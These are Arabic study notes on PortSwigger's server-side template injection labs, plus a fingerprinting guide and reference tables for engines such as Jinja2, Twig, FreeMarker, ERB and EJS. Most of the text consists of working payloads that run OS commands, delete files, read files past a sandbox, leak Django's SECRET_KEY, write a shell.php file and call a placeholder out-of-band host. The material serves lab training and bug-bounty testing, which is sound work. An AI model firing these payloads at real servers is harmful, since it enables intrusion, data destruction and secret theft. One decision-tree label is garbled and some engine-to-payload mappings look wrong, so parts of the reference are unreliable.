سأقدم لك ملاحظة منظمة عن مختبرات **SSTI** في PortSwigger (7 مختبرات)، مصنفة حسب **جوهر آلية الاستغلال**، مع الحمولة النموذجية وشرح مبسط لما تفعله كل حمولة، لتتمكن من مراجعتها بسرعة وفهم المنطق وراء كل حل.

### 📝 ملاحظاتك الكاملة عن مختبرات SSTI في PortSwigger

**1. Basic Server-Side Template Injection (ERB - Ruby)**
*   **الجوهر**: التطبيق يدمج مدخلاتك مباشرة في قالب **ERB** (Ruby) دون أي تنقية. ناتج التقييم يظهر في الاستجابة.
*   **الحمولة**: `<%= system("rm /home/carlos/morale.txt") %>`
*   **ماذا تفعل**: `<%= ... %>` هو وسم تقييم ERB. الدالة `system()` تنفذ أمر نظام التشغيل المحدد. عند حقنها في معامل `message`، يقيّمها الخادم وينفذ الأمر، مما يحذف ملف كارلوس.

**2. Basic Server-Side Template Injection (Code Context) (Tornado - Python)**
*   **الجوهر**: مدخلاتك تُدرج في **سياق كود** داخل قالب Tornado (Python)، وليس كمتغير عادي. يمكنك الهروب من التعبير الأصلي وحقن تعليمات Python.
*   **الحمولة**: `user.name}}{% import os %}{{os.system('rm /home/carlos/morale.txt')`
*   **ماذا تفعل**: `}}` تغلق تعبير Tornado الأصلي (`{{user.name}}`). `{% ... %}` هو وسم لتعليمات Python. `import os` يستورد وحدة نظام التشغيل، و `os.system()` ينفذ الأمر. عند عرض التعليق، يتم تقييم القالب وتنفيذ الأمر.

**3. Server-Side Template Injection Using Documentation (Freemarker - Java)**
*   **الجوهر**: تحتاج أولاً إلى **تحديد محرك القوالب**. ترسل تعبيرًا غير صالح (مثل `${foobar}`) لتحفيز رسالة خطأ تكشف اسم المحرك (Freemarker). ثم تستخدم **التوثيق** لإيجاد طريقة لتنفيذ الأوامر.
*   **الحمولة**: `<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("rm /home/carlos/morale.txt") }`
*   **ماذا تفعل**: `?new()` هو دالة مدمجة في Freemarker تسمح بإنشاء كائنات Java. الفئة `freemarker.template.utility.Execute` لديها دالة تنفيذ أوامر. يتم تعيينها إلى `ex` ثم استدعاؤها بالأمر المطلوب. هذا هو الاستغلال الموثق الذي نشره @albinowax.

**4. Server-Side Template Injection in an Unknown Language with a Documented Exploit**
*   **الجوهر**: محرك القوالب غير معروف، لكن يمكنك **تحديده** عبر إرسال تعبيرات رياضية بأقواس مختلفة (`${7*7}`، `{{7*7}}`، `<%= 7*7 %>`، إلخ). عندما ترى أيها يعيد `49`، تعرف المحرك. ثم تبحث عن استغلال موثق له.
*   **الحمولة**: تعتمد على المحرك المكتشف (مثل Freemarker، Twig، إلخ). راجع مختبر 3 و5 كأمثلة.
*   **ماذا تفعل**: هذه هي **المرحلة الاستكشافية**. أنت تختبر عدة صيغ لتحديد المحرك، ثم تستخدم التوثيق أو استغلالًا معروفًا (مثل `?new()` في Freemarker أو `system()` في ERB) لتنفيذ الأوامر.

**5. Server-Side Template Injection in a Sandboxed Environment (Freemarker - Java)**
*   **الجوهر**: محرك Freemarker يعمل داخل **بيئة معزولة (sandbox)** تمنع الوصول المباشر إلى الفئات الخطرة. الحل هو **الهروب من الصندوق الرملي** عبر سلسلة من استدعاءات الدوال (method chaining) للوصول إلى `ClassLoader` أو `ProtectionDomain` ثم قراءة الملف.
*   **الحمولة**: `${product.getClass().getProtectionDomain().getCodeSource().getLocation().toURI().resolve('/home/carlos/my_password.txt').toURL().openStream().readAllBytes()?join(" ")}`
*   **ماذا تفعل**: تبدأ من الكائن `product` المتاح، وتستدعي سلسلة من الدوال (`getClass` → `getProtectionDomain` → `getCodeSource` → `getLocation`) للوصول إلى مسار نظام الملفات. ثم `resolve` يبني مسار الملف المستهدف، `openStream` يفتحه، `readAllBytes` يقرأ محتواه كبايتات، و `?join(" ")` يحول البايتات إلى سلسلة نصية (أرقام ASCII) تظهر في الاستجابة. بعد ذلك تحول الأرقام إلى نص.

**6. Server-Side Template Injection with Information Disclosure via User-Supplied Objects (Django - Python)**
*   **الجوهر**: الهدف ليس تنفيذ أوامر، بل **تسريب بيانات حساسة** (المفتاح السري `SECRET_KEY` للإطار). تحتاج إلى تحديد الإطار (Django) واستخدام وسم `{% debug %}` لعرض الكائنات المتاحة، ثم الوصول إلى `settings.SECRET_KEY`.
*   **الحمولة**: `{{settings.SECRET_KEY}}`
*   **ماذا تفعل**: بعد استخدام `{% debug %}` لاستكشاف الكائنات المتاحة (والتي تكشف إمكانية الوصول إلى `settings`)، تستخدم تعبير Django `{{ ... }}` لطباعة قيمة `SECRET_KEY` مباشرة في الصفحة.

**7. Server-Side Template Injection with a Custom Exploit (PHP - Twig/محرك مخصص)**
*   **الجوهر**: استغلال متقدم يتطلب **فهم الكائنات المخصصة** في التطبيق (مثل `user` و `setAvatar` و `gdprDelete`). الهدف هو حذف ملف `.ssh/id_rsa` الخاص بكارلوس باستخدام وظائف التطبيق نفسه، وليس أوامر نظام مباشرة.
*   **الحمولة**: سلسلة من الاستدعاءات مثل `user.setAvatar('/home/carlos/.ssh/id_rsa','image/jpg')` ثم `user.gdprDelete()`.
*   **ماذا تفعل**: تستخدم `setAvatar` لتعيين الملف المستهدف كصورة رمزية (avatar). ثم تستدعي `gdprDelete()`، التي تحذف الصورة الرمزية (والتي هي الملف المستهدف). هذا **استغلال منطق الأعمال (business logic)** بدلاً من تنفيذ أوامر مباشرة.

### 💡 ملخص سريع لآليات SSTI

| المختبر                       | المحرك/اللغة    | نوع الاستغلال            | المفتاح                                       |
| :---------------------------- | :-------------- | :----------------------- | :-------------------------------------------- |
| **1. Basic (ERB)**            | Ruby/ERB        | تنفيذ أوامر مباشر        | `<%= system(...) %>`                          |
| **2. Basic (Code Context)**   | Python/Tornado  | الهروب من سياق التعبير   | `}}{% import os %}{{os.system(...)`           |
| **3. Using Documentation**    | Java/Freemarker | استغلال موثق             | `?new()` + `Execute` class                    |
| **4. Unknown Language**       | (متغير)         | تحديد المحرك أولاً       | `${7*7}`، `{{7*7}}`، `<%= 7*7 %>`             |
| **5. Sandboxed**              | Java/Freemarker | الهروب من الصندوق الرملي | سلسلة `getClass()...getProtectionDomain()...` |
| **6. Information Disclosure** | Python/Django   | تسريب بيانات             | `{% debug %}` → `{{settings.SECRET_KEY}}`     |
| **7. Custom Exploit**         | PHP/Twig (مخصص) | استغلال منطق الأعمال     | `setAvatar` → `gdprDelete()`                  |

**تذكير أساسي**: جوهر SSTI هو **إقناع محرك القوالب بتقييم مدخلاتك ككود**. ابدأ دائمًا بـ **`${7*7}` أو `{{7*7}}` أو `<%= 7*7 %>`** لتحديد ما إذا كان هناك تقييم وما هو المحرك. ثم انتقل من "قراءة المتغيرات" إلى "تنفيذ الأوامر" باستخدام التوثيق أو الاستغلالات المعروفة. إذا كان هناك صندوق رملي، فابحث عن **سلسلة استدعاءات (method chaining)** تصل إلى فئة خطرة. إذا كان الهدف هو تسريب بيانات، فابحث عن كائنات مثل `settings` أو `debug`.


---

## 🎯 الدليل الشامل لتحديد محرك القوالب (Template Engine Fingerprinting & Decision Tree)

لتحديد أي محرك قوالب يعمل في السيرفر بدقة عند اكتشاف ثغرة **SSTI (Server-Side Template Injection)**، نتبع منهجية علمية من 4 مراحل:
1. **حمولة الاستكشاف الشاملة (Polyglot Detection)** لكشف وجود تقييم أو استخراج خطأ.
2. **شجرة القرارات الحسابية (Mathematical Decision Tree)** للتفريق الدقيق بين المحركات المتشابهة عبر تطابق الأنواع (Type Coercion).
3. **كشف المحرك عبر رسائل الخطأ (Error-Based Fingerprinting)** عند تفعيل وضع التصحيح (Debug Mode).
4. **التحقق في البيئات العمياء (Blind / Out-of-Band Detection)** عند غياب المخرجات المباشرة.

---

### ⚡ 1. حمولة الاستكشاف الشاملة (The Detection Polyglot)

قبل تجربة كل محرك على حدة، ابدأ بحقن الحمولة الجامعة التالية المكونة من محارف خاصة بأشهر المحركات:
```text
${{<%[%'"}}%\
```
* **الهدف**: تتكون هذه الحمولة من تسلسلات إغلاق وفتح شائعة في معظم محركات القوالب.
* **النتيجة المتوقعة**:
  * **إذا ظهر خطأ 500 أو استثناء برمجي (Stack Trace)**: سيكشف الخطأ اسم المحرك فوراً (مثل `Jinja2`, `Freemarker`, `Twig`, `Smarty`).
  * **إذا تم حذف بعض المحارف أو تجاهلها**: هذا يؤكد وجود معالجة قوالب ديناميكية بالخلفية.

---

### 🗺️ 2. شجرة القرارات الحسابية المتكاملة (Decision Tree)

تعتمد هذه الشجرة (المطورة عن منهجية James Kettle / PortSwigger) على سلوك لغات البرمجة المختلفة في التعامل مع العمليات الحسابية وتطابق الأنواع (Type Coercion):

```mermaid
flowchart TD
    Start["ابدأ بالحقن: ${{<%[%'\"}}%\\"] --> Q1{"هل حدث خطأ أو تقييم؟"}
    
    Q1 -->|فحص عائلة الدولار| D1["احقن: ${7*7}"]
    Q1 -->|فحص عائلة الأقواس المزدوجة| B1["احقن: {{7*7}}"]
    Q1 -->|فحص عائلة الوسوم| E1["احقن: <%= 7*7 %>"]
    Q1 -->|فحص الهاش| H1["احقن: #{7*7}"]

    %% فرع الدولار
    D1 -- "أعادت 49" --> D2["احقن: ${7*'7'}"]
    D2 -- "أعادت 49" --> Velocity["Apache Velocity (Java)"]
    D2 -- "أاحقن: ${7عادت 7777777 أو خطأ" --> FreeMarker["Apache FreeMarker (Java)"]
    D1 -- "أعادت azb" --> Mako["احقن: ${\"z\".join(\"ab\")}<br/>Mako (Python)"]
    D1 -- "أعادت ab" --> Smarty1["احقن: a{*comment*}b<br/>Smarty (PHP)"]

    %% فرع الأقواس المزدوجة
    B1 -- "أعادت 49" --> B2["احقن: {{7*'7'}}"]
    B2 -- "أعادت 49" --> Twig["Twig (PHP)"]
    B2 -- "أعادت 7777777" --> JinjaCheck{"Jinja2 أم Tornado؟"}
    JinjaCheck -- "احقن {{config}} ونجح" --> Jinja2["Jinja2 (Python / Flask)"]
    JinjaCheck -- "احقن {{handler}} ونجح" --> Tornado["Tornado (Python)"]
    B1 -- "لم تُقيّم (طبعت كما هي)" --> DjangoCheck["احقن: {{ 7|add:7 }} أو {% debug %}<br/>Django (Python)"]

    %% فرع الوسوم
    E1 -- "أعادت 49" --> E2{"Ruby أم Node.js؟"}
    E2 -- "احقن: <%= 7.class %>" --> ERB["Ruby ERB"]
    E2 -- "احقن: <%= typeof process %>" --> EJS["Node.js EJS"]

    %% فرع الهاش والوسوم الأخرى
    H1 -- "أعادت 49" --> PugRuby["Ruby String Interpolation / Pug (Node.js)"]
    Q1 -->|Spring / Java| S1["احقن: *{7*7} أو [ [ ${7*7} ] ]<br/>Spring Thymeleaf (SpEL)"]
    Q1 -->|ASP.NET C#| R1["احقن: @(7*7)<br/>ASP.NET Razor"]
```

---

### 🔬 3. خطوات الفحص التفصيلي والتمايز بين المحركات

#### أولاً: عائلة الأقواس المزدوجة `{{ ... }}`
تستخدمها أشهر محركات Python و PHP، والتمايز بينها يكون كالتالي:

1. **الخطوة 1**: احقن `{{7*7}}`
   * إذا طُبعت `49`: المحرك يقبل العمليات التعبيرية (Jinja2, Twig, Tornado).
   * إذا لم تُقيّم وطُبعت `{{7*7}}`: قد يكون المحرك **Django** (لأن Django يرفض العمليات الرياضية عمداً)، جرب وسم: `{% debug %}` أو فلتر: `{{ 7|add:7 }}` (إذا ظهر `14` فهو Django).
   * **تنبيه CSTI**: إذا كانت `49` تظهر في فاحص المتصفح (Inspect Element) لكنها لا تظهر في Burp Repeater (Raw Response)، فهذا **Client-Side Template Injection** (مثل Vue.js أو AngularJS) وليس SSTI!

2. **الخطوة 2 (التفريق بين Python و PHP)**: احقن `{{7*'7'}}`
   * **إذا طُبعت `49`** ⬅️ **Twig (PHP)**: لأن PHP لغة ضعيفة النمط (Weakly Typed) وتقوم بتحويل النص `'7'` تلقائياً إلى رقم `7` ليصبح `7 * 7 = 49`.
   * **إذا طُبعت `7777777`** ⬅️ **Jinja2 أو Tornado (Python)**: لأن Python تكرر النصوص عند ضربها بأرقام (`'7' * 7`).

3. **الخطوة 3 (التفريق بين Jinja2 و Tornado)**:
   * احقن: `{{config}}` أو `{{self}}` ⬅️ إذا أعادت كائن الإعدادات، فالمحرك هو **Jinja2 (Flask)**.
   * احقن: `{{handler}}` أو `{{handler.settings}}` ⬅️ إذا أعادت كائن المعالج، فالمحرك هو **Tornado**.

---

#### ثانياً: عائلة علامة الدولار `${ ... }`
شائعة جداً في بيئات Java (Enterprise) وبعض محركات Python/PHP:

1. **الخطوة 1**: احقن `${7*7}`
   * إذا طُبعت `49`، فانتقل للخطوة 2.

2. **الخطوة 2 (التفريق بين FreeMarker و Velocity)**: احقن `${7*'7'}`
   * **إذا طُبعت `49`** ⬅️ **Apache Velocity (Java)**: لأن Velocity يقوم بتحويل النص إلى رقم تلقائياً ويضرب.
   * **إذا ظهر خطأ أو طُبعت `7777777`** ⬅️ **Apache FreeMarker (Java)**: لأن FreeMarker لغة صارمة في الأنواع وترمي استثناءً عند ضرب رقم في نص.
   * للتأكد التام من FreeMarker: جرب وسماً مخصصاً مثل `<#assign x=123>${x}`.

3. **التحقق من Mako (Python)**:
   * احقن: `${"z".join("ab")}` ⬅️ إذا طُبعت `azb` فالمحرك هو **Mako**.

4. **التحقق من Smarty (PHP)**:
   * احقن: `a{*comment*}b` ⬅️ إذا طُبعت `ab` (تم تجاهل التعليق) فالمحرك هو **Smarty**.

---

#### ثالثاً: عائلة وسوم التقييم `<%= ... %>`
شائعة في بيئات Ruby و Node.js:

1. احقن: `<%= 7*7 %>`
   * إذا طُبعت `49`، فالمحرك إما **ERB (Ruby)** أو **EJS (Node.js)**.

2. **التفريق بين Ruby و Node.js**:
   * احقن: `<%= 7.class %>` ⬅️ إذا طُبعت `Integer` فالمحرك هو **Ruby (ERB)**.
   * احقن: `<%= typeof process %>` أو `<%= 7===7 %>` ⬅️ إذا طُبعت `object` أو `true` فالمحرك هو **Node.js (EJS)**.

---

#### رابعاً: عائلة Spring Boot و Java Expression Language
تستخدم أطر عمل Spring صيغاً فريدة:
* احقن: `*{7*7}` أو `[ [ ${7*7} ] ]` ⬅️ إذا طُبعت `49` فالمحرك هو **Thymeleaf**.
* احقن: `${T(java.lang.Math).pow(7,2)}` ⬅️ إذا طُبعت `49.0` فهو **Spring Expression Language (SpEL)**.

---

### 💥 4. كشف المحرك عبر رسائل الخطأ الموجهة (Error-Based Probes)

عندما يعيد السيرفر صفحة خطأ أو تفاصيل استثناء (Stack Trace)، يمكنك إرسال تعبيرات تكسر بنية محركات معينة عمداً لإجبارها على إظهار اسمها:

| المحرك المستهدف | حمولة استدعاء الخطأ العمدي | شكل الخطأ المتوقع في الاستجابة (Error Signature) |
| :--- | :--- | :--- |
| **FreeMarker** | `${foobar}` أو `<#invalid_tag>` | `freemarker.core.InvalidReferenceException` أو `freemarker.template.TemplateNotFoundException` |
| **Apache Velocity** | `#set($x=)` أو `#invalidDirective` | `org.apache.velocity.exception.ParseErrorException` |
| **Jinja2** | `{{ 7/0 }}` أو `{% invalid %}` | `jinja2.exceptions.TemplateSyntaxError` أو `ZeroDivisionError: division by zero` |
| **Twig** | `{{ 7/0 }}` أو `{% invalid %}` | `Twig\Error\SyntaxError` أو `DivisionByZeroError` |
| **Smarty** | `{invalid_tag}` أو `{php}` | `SmartyCompilerException: Unrecognized tag` |
| **Django** | `{% invalid %}` | `django.template.exceptions.TemplateSyntaxError` |
| **Ruby ERB** | `<%= 7/0 %>` | `ZeroDivisionError: divided by 0` أو `ActionView::Template::Error` |
| **Node.js EJS** | `<%= invalid_var %>` | `ReferenceError: invalid_var is not defined` أو `ejs.min.js` |
| **Thymeleaf** | `${invalid_var}` | `org.thymeleaf.exceptions.TemplateProcessingException` |
| **ASP.NET Razor** | `@(invalid_var)` | `System.Web.HttpCompileException: CS0103: The name 'invalid_var' does not exist` |

---

### 📊 5. الجدول المرجعي الشامل لجميع محركات القوالب

| المحرك (Engine) | البيئة واللغة | صيغة التقييم القياسية | فحص التمايز السريع | حمولة إثبات الضرر (PoC / RCE) |
| :--- | :--- | :--- | :--- | :--- |
| **Jinja2** | Python (Flask) | `{{ 7*7 }}` | `{{7*'7'}}` ⬅️ `7777777` | `{{ self.__init__.__globals__.__builtins__.__import__('os').popen('id').read() }}` |
| **Twig** | PHP (Symfony) | `{{ 7*7 }}` | `{{7*'7'}}` ⬅️ `49` | `{{ ['id']\|filter('system') }}` |
| **FreeMarker** | Java | `${ 7*7 }` | `${7*'7'}` ⬅️ خطأ / استثناء | `<#assign ex="freemarker.template.utility.Execute"?new()> ${ ex("id") }` |
| **Velocity** | Java | `${ 7*7 }` | `${7*'7'}` ⬅️ `49` | `#set($e="exp") #set($cl=$e.getClass().forName("java.lang.Runtime")) $cl.getRuntime().exec("id")` |
| **Thymeleaf** | Java (Spring) | `*{7*7}` أو `[ [ ${7*7} ] ]` | `${T(java.lang.Math).pow(7,2)}` | `${T(java.lang.Runtime).getRuntime().exec('id')}` |
| **Tornado** | Python | `{{ 7*7 }}` | `{{ handler.settings }}` | `{% import os %}{{ os.popen('id').read() }}` |
| **Django** | Python | `{% ... %}` / `{{ ... }}` | `{% debug %}` (يرفض العمليات الحسابية) | استكشاف وتسريب المتغيرات: `{{ settings.SECRET_KEY }}` |
| **ERB** | Ruby (Rails) | `<%= 7*7 %>` | `<%= 7.class %>` ⬅️ `Integer` | `<%= system('id') %>` أو `<%= \`id\` %>` |
| **EJS** | Node.js (Express)| `<%= 7*7 %>` | `<%= typeof process %>` ⬅️ `object` | `<%= global.process.mainModule.require('child_process').execSync('id') %>` |
| **Pug (Jade)** | Node.js | `#{ 7*7 }` | `- var x = 7*7; = x` | `#{root.process.mainModule.require('child_process').spawnSync('id').stdout}` |
| **Smarty** | PHP | `{ 7*7 }` أو `${7*7}` | `a{*comment*}b` ⬅️ `ab` | `{system('id')}` أو `{Smarty_Internal_Write_File::writeFile('shell.php','<?php phpinfo(); ?>',true)}` |
| **Mako** | Python | `${ 7*7 }` | `${\"z\".join(\"ab\")}` ⬅️ `azb` | `<% import os; x=os.popen('id').read() %>${x}` |
| **Slim** | Ruby | `output = 7*7` | `#{ 7*7 }` | `= \`id\`` |
| **Razor** | C# (ASP.NET) | `@(7*7)` | `@DateTime.Now` | `@{ System.Diagnostics.Process.Start("cmd.exe", "/c id"); }` |

---

### 🕵️ 6. الفحص في البيئات العمياء (Blind SSTI & Out-of-Band)

إذا لم يظهر ناتج التقييم الحسابي أو رسائل الخطأ في الاستجابة (Blind SSTI)، نلجأ إلى تقنيتين:

#### أ. تأخير الوقت (Time-Based Delays):
* **Python (Jinja2)**:
  ```jinja2
  {{ self.__init__.__globals__.__builtins__.__import__('time').sleep(5) }}
  ```
* **PHP (Twig)**:
  ```twig
  {{ ['sleep 5']|filter('system') }}
  ```
* **Ruby (ERB)**:
  ```ruby
  <%= sleep(5) %>
  ```
* **Java (FreeMarker / Thymeleaf)**:
  ```java
  ${T(java.lang.Thread).sleep(5000)}
  ```
* **Node.js (EJS)**:
  ```javascript
  <%= global.process.mainModule.require('child_process').execSync('sleep 5') %>
  ```

#### ب. استدعاء خارجي خارج النطاق (Out-of-Band / OAST via Burp Collaborator):
ارسل أمراً يجبر السيرفر على عمل طلب DNS أو HTTP لسيرفرك:
```bash
curl http://YOUR-SUBDOMAIN.oastify.com
nslookup YOUR-SUBDOMAIN.oastify.com
```

---

### 📋 7. القائمة المرجعية السريعة (SSTI Hunting Checklist)

1. **اكتشف النقطة الحساسة**: ابحث عن حقول الإدخال المنعكسة في الإيميلات، الفواتير، صفحات 404، قوالب العرض، وأسماء الملفات.
2. **ارسل مجس الاستكشاف الأول**: `${{<%[%'"}}%\` وراقب هل يحدث خطأ 500 أو تشويه في الصفحة.
3. **حدد عائلة التعبير**: ابدأ بـ `${7*7}` ثم `{{7*7}}` ثم `<%= 7*7 %>` لمعرفة أي قوس تم تقييمه إلى `49`.
4. **طبق فحص التمايز الحاسم**:
   * إذا كان `{{7*7}}`: احقن `{{7*'7'}}` (إذا كان `49` فهو **Twig**، وإذا كان `7777777` فهو **Jinja2**).
   * إذا كان `${7*7}`: احقن `${7*'7'}` (إذا كان `49` فهو **Velocity**، وإذا كان خطأ فهو **FreeMarker**).
5. **انتقل للاستغلال الموثق أو فك العزل**:
   * راجع: [[07-server-side-vulnerabilities/04-command-injection-and-ssti/template-injection-jinja-twig|🧬 الدليل الشامل لـ SSTI وتنفيذ أوامر RCE في المستودع]] للحصول على كامل الحمولات المتقدمة وطرق الهروب من الساندبوكس (Sandbox Escape).

---

## ✅ حد التوقف وإثبات الضرر للتقرير (Safe PoC & When to Stop)

* **متى تتوقف فوراً (Stop Condition):**
  * توقف بمجرد إثبات تقييم الخادم لتعبير رياضي غير ضار (مثل ناتج عملية حسابية بسيطة) أو إشارة DNS غير ضارة لنطاق تملكه.
  * **لا** تستخرج متغيرات البيئة أو المفاتيح السرية، ولا تُنفّذ أوامر نظام لتصفح الخادم أو تعديل الملفات.
* **أقل دليل مطلوب لقبول التقرير (Minimal Proof for Triage):**
  * طلب واستجابة HTTP تُظهر إدخال التعبير غير الضار وناتج تقييمه الفعلي من جانب الخادم (وليس من المتصفح).
  * تحديد محرك القوالب المحتمل إن أمكن مع لقطة شاشة واضحة.
* **ملاحظة لإغلاق التقرير (Impact & Fix):**
  * اقترح فصل البيانات عن القوالب تماماً (عدم دمج مدخلات المستخدم كجزء من القالب)، واستخدام محركات Logic-less أو Sandbox صارم ومحدّث.
